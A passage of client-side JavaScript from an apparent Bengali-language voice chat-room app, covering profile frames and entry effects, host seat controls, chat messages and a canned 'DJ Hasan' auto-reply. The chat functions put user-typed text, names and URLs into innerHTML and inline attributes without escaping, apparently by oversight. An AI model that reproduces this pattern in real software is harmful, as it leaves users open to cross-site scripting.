                                <strong style="font-size:13px; color:#fde047;">${entry.name}</strong><br>
                                <input type="text" value="${entry.url}" style="background:#0f172a; color:#cbd5e1; border:1px solid #475569; font-size:10px; padding:3px 6px; width:140px; border-radius:4px; margin-top:4px;" onchange="updateEntryConfigUrl('${entry.id}', this.value)">
                            </div>
                        </div>
                        <button style="background:linear-gradient(90deg, #9333ea, #db2777);" onclick="applyDynamicEntryLink('${entry.id}')">এন্ট্রি সেট</button>
                    </div>
                `;
            });
        }
    }

    function updateFrameConfigUrl(id, newUrl) {
        let item = frameListConfig.find(f => f.id === id);
        if(item) item.url = newUrl;
    }
    function updateEntryConfigUrl(id, newUrl) {
        let item = entryEffectListConfig.find(e => e.id === id);
        if(item) item.url = newUrl;
    }

    function applyDynamicFrameLink(id) {
        let item = frameListConfig.find(f => f.id === id);
        if(!item || !item.url) { alert("মুকুটের লিংকটি সঠিক নয়!"); return; }
        currentUser.activeFrameUrl = item.url;
        currentUser.activeFrameName = item.name;
        syncCurrentUserOnSeats();
        updateDashGearStatus();
        closeCrownPanel();
        if(document.getElementById('room-screen').classList.contains('active')) {
            appendRoomSystemAlert(`${currentUser.name} "${item.name}" মুকুট লাগিয়েছেন।`);
        }
    }

    function applyDynamicEntryLink(id) {
        let item = entryEffectListConfig.find(e => e.id === id);
        if(!item || !item.url) { alert("এন্ট্রির লিংকটি সঠিক নয়!"); return; }
        currentUser.activeEntryUrl = item.url;
        currentUser.activeEntryBadge = item.badge;
        currentUser.activeEntryName = item.name;
        syncCurrentUserOnSeats();
        updateDashGearStatus();
        closeCrownPanel();
        if(document.getElementById('room-screen').classList.contains('active')) {
            triggerUserEntryBanner(currentUser.name, currentUser.avatar, item.url, item.badge);
        }
    }

    function updateDashGearStatus() {
        const el = document.getElementById('dash-gear-status');
        if(el) {
            el.innerText = `মুকুট: ${currentUser.activeFrameName} | এন্ট্রি: ${currentUser.activeEntryBadge}`;
        }
    }

    function handleSeatClick(index) {
        selectedSeatIndex = index;
        const seat = seats[index];
        const container = document.getElementById('action-buttons-container');
        container.innerHTML = ""; 

        const hostSeatUser = seats[0].user;
        const amITheHost = !!(hostSeatUser && hostSeatUser.username === currentUser.username);
        const isMyOwnSeat = !!(seat.user && seat.user.username === currentUser.username);

        document.getElementById('action-sheet-title').innerText = `Seat ${index + 1} Options`;

        if (seat.status === "occupied" && seat.user) {
            container.innerHTML += `<button class="action-btn" style="color:#38bdf8; font-weight:800;" onclick="closeActionPanel(); openUserProfileModal(seats[${index}].user);"><span class="material-icons">person</span> প্রোফাইল দেখুন (imo ভিউ)</button>`;
        }

        if (isMyOwnSeat) {
            container.innerHTML += seat.isMuted
                ? `<button class="action-btn" onclick="selfUnmute(${index})"><span class="material-icons">mic</span> Unmute</button>`
                : `<button class="action-btn" onclick="selfMute(${index})"><span class="material-icons">mic_off</span> Mute</button>`;
            container.innerHTML += `<button class="action-btn" onclick="selfDown(${index})" style="color:#fb7185;"><span class="material-icons">arrow_downward</span> Leave Seat</button>`;
            openActionPanel(); return;
        }

        if (amITheHost && index !== 0) {
            container.innerHTML += `<button class="action-btn" onclick="hostLockSeat(${index})"><span class="material-icons" style="color:#f43f5e;">lock</span> Lock Seat</button>`;
            container.innerHTML += `<button class="action-btn" onclick="hostUnlockSeat(${index})"><span class="material-icons" style="color:#4ade80;">lock_open</span> Unlock Seat</button>`;

            if (seat.status === "occupied") {
                container.innerHTML += seat.isMuted
                    ? `<button class="action-btn" onclick="hostUnmuteUser(${index})"><span class="material-icons">mic</span> Unmute Member</button>`
                    : `<button class="action-btn" onclick="hostMuteUser(${index})"><span class="material-icons">mic_off</span> Mute Member</button>`;
                container.innerHTML += `<button class="action-btn" onclick="hostKickUser(${index})" style="color:#fb7185;"><span class="material-icons">gavel</span> Kick from Seat</button>`;
            }
            openActionPanel(); return;
        }

        if (seat.status === "free") {
            const prevIdx = seats.findIndex(s => s.user && s.user.username === currentUser.username);
            seats.forEach(s => { if(s.user && s.user.username === currentUser.username) { s.status = "free"; s.user = null; s.isMuted = false; } });
            seat.status = "occupied";
            seat.user = { ...currentUser };
            buildSeatsGrid();
            checkHostControlsVisibility();

            if(prevIdx !== -1 && prevIdx !== index) {
                appendRoomSystemAlert(`${currentUser.name} ${prevIdx + 1} নম্বর সিট থেকে ${index + 1} নম্বর সিটে গেছেন।`);
            } else {
                appendRoomSystemAlert(`${currentUser.name} ${index + 1} নম্বর সিটে বসেছেন।`);
            }
        } else if (seat.status === "locked") {
            alert("এই সিটটি লক করা আছে!");
        }
    }

    function hostLockSeat(idx) { seats[idx].status = "locked"; seats[idx].user = null; seats[idx].isMuted = false; closeActionPanel(); buildSeatsGrid(); appendRoomSystemAlert(`🔒 ${idx + 1} নম্বর সিট লক করা হয়েছে।`); }
    function hostUnlockSeat(idx) { seats[idx].status = "free"; closeActionPanel(); buildSeatsGrid(); appendRoomSystemAlert(`🔓 ${idx + 1} নম্বর সিট আনলক করা হয়েছে।`); }
    function hostMuteUser(idx) { seats[idx].isMuted = true; closeActionPanel(); buildSeatsGrid(); }
    function hostUnmuteUser(idx) { seats[idx].isMuted = false; closeActionPanel(); buildSeatsGrid(); }
    function hostKickUser(idx) { seats[idx].status = "free"; seats[idx].user = null; seats[idx].isMuted = false; closeActionPanel(); buildSeatsGrid(); }
    function selfMute(idx) { seats[idx].isMuted = true; closeActionPanel(); buildSeatsGrid(); }
    function selfUnmute(idx) { seats[idx].isMuted = false; closeActionPanel(); buildSeatsGrid(); }
    function selfDown(idx) { seats[idx].status = "free"; seats[idx].user = null; seats[idx].isMuted = false; closeActionPanel(); buildSeatsGrid(); checkHostControlsVisibility(); }

    function sendGlobalChatMessage() {
        const input = document.getElementById('global-chat-input');
        const text = input.value.trim();
        if(!text) return;
        const box = document.getElementById('global-chat-box');
        const msgDiv = document.createElement('div');
        msgDiv.classList.add('msg-with-avatar');
        let avatarContent = currentUser.avatar ? `<img src="${currentUser.avatar}" />` : currentUser.name.charAt(0);
        let frameStyle = currentUser.activeFrameUrl ? `style="background-image: url('${currentUser.activeFrameUrl}');"` : "";
        msgDiv.innerHTML = `
            <div class="avatar-container-fixed">
                <div class="inner-profile-pic">${avatarContent}</div>
                <div class="frame-layer-svg" ${frameStyle}></div>
            </div>
            <div class="msg-bubble-content">
                <div class="msg-user-name">${currentUser.name}</div>
                <div class="msg-text-main">${text}</div>
            </div>
        `;
        box.appendChild(msgDiv);
        input.value = "";
        box.scrollTop = box.scrollHeight;
    }

    function sendRoomMessage() {
        const input = document.getElementById('room-msg-input');
        const text = input.value.trim();
        if(!text) return;

        if(text.toLowerCase() === '/join') {
            triggerUserEntryBanner(currentUser.name, currentUser.avatar, currentUser.activeEntryUrl, currentUser.activeEntryBadge);
            input.value = "";
            return;
        }

        const container = document.getElementById('room-chat-container');
        const msgDiv = document.createElement('div');
        msgDiv.classList.add('msg-dark-wrap');
        let avatarContent = currentUser.avatar ? `<img src="${currentUser.avatar}" />` : currentUser.name.charAt(0);
        let frameStyle = currentUser.activeFrameUrl ? `style="background-image: url('${currentUser.activeFrameUrl}');"` : "";
        msgDiv.innerHTML = `
            <div class="avatar-container-fixed">
                <div class="inner-profile-pic">${avatarContent}</div>
                <div class="frame-layer-svg" ${frameStyle}></div>
            </div>
            <div class="msg-dark-bubble">
                <div class="msg-user-name" style="color:#38bdf8;">${currentUser.name}</div>
                <div style="font-size:14px; font-weight: 600; color:#fff;">${text}</div>
            </div>
        `;
        container.appendChild(msgDiv);
        input.value = "";
        container.scrollTop = container.scrollHeight;

        setTimeout(() => {
            appendDjHasanAutoReply("HI.👋 I'M DJ HASAN");
        }, 450);
    }

    function appendDjHasanAutoReply(replyText) {
        const container = document.getElementById('room-chat-container');
        const replyDiv = document.createElement('div');
        replyDiv.classList.add('msg-dark-wrap');

        let djAvatar = djHasanHostConfig.avatar
            ? `<img src="${djHasanHostConfig.avatar}" />`
            : `DJ`;
        let djFrameStyle = djHasanHostConfig.activeFrameUrl
            ? `style="background-image: url('${djHasanHostConfig.activeFrameUrl}');"`
            : "";

        replyDiv.innerHTML = `
            <div class="avatar-container-fixed">
                <div class="inner-profile-pic" style="background:linear-gradient(135deg,#f59e0b,#ec4899);">${djAvatar}</div>
                <div class="frame-layer-svg" ${djFrameStyle}></div>
            </div>
            <div class="msg-dark-bubble" style="border-color:rgba(250,204,21,0.35);">
                <div class="msg-user-name" style="color:#fde047;">${djHasanHostConfig.name}</div>
                <div style="font-size:14px; font-weight:800; color:#ffffff;">${replyText}</div>
            </div>
        `;
        container.appendChild(replyDiv);
        container.scrollTop = container.scrollHeight;
    }

    function appendRoomSystemAlert(msg) {
        const container = document.getElementById('room-chat-container');
        const msgDiv = document.createElement('div');
        msgDiv.classList.add('msg-dark-wrap');
        msgDiv.innerHTML = `
            <div class="avatar-container-fixed"><div class="inner-profile-pic" style="background:linear-gradient(135deg,#f43f5e,#8b5cf6);">DJ</div></div>
            <div class="msg-dark-bubble" style="background: rgba(244, 63, 94, 0.16); border-color: rgba(244, 63, 94, 0.35);">
                <div class="msg-user-name" style="color:#fb7185;">DJ System</div>
                <div style="font-size:12px; color:#fecdd3; font-weight:600;">${msg}</div>
            </div>
        `;
        container.appendChild(msgDiv);
        container.scrollTop = container.scrollHeight;
    }

    function openActionPanel() { document.getElementById('action-panel').style.display = 'flex'; }
    function closeActionPanel() { document.getElementById('action-panel').style.display = 'none'; }
    function switchScreen(screenId) {
        document.querySelectorAll('.screen').forEach(s => s.classList.remove('active'));
        document.getElementById(screenId).classList.add('active');
    }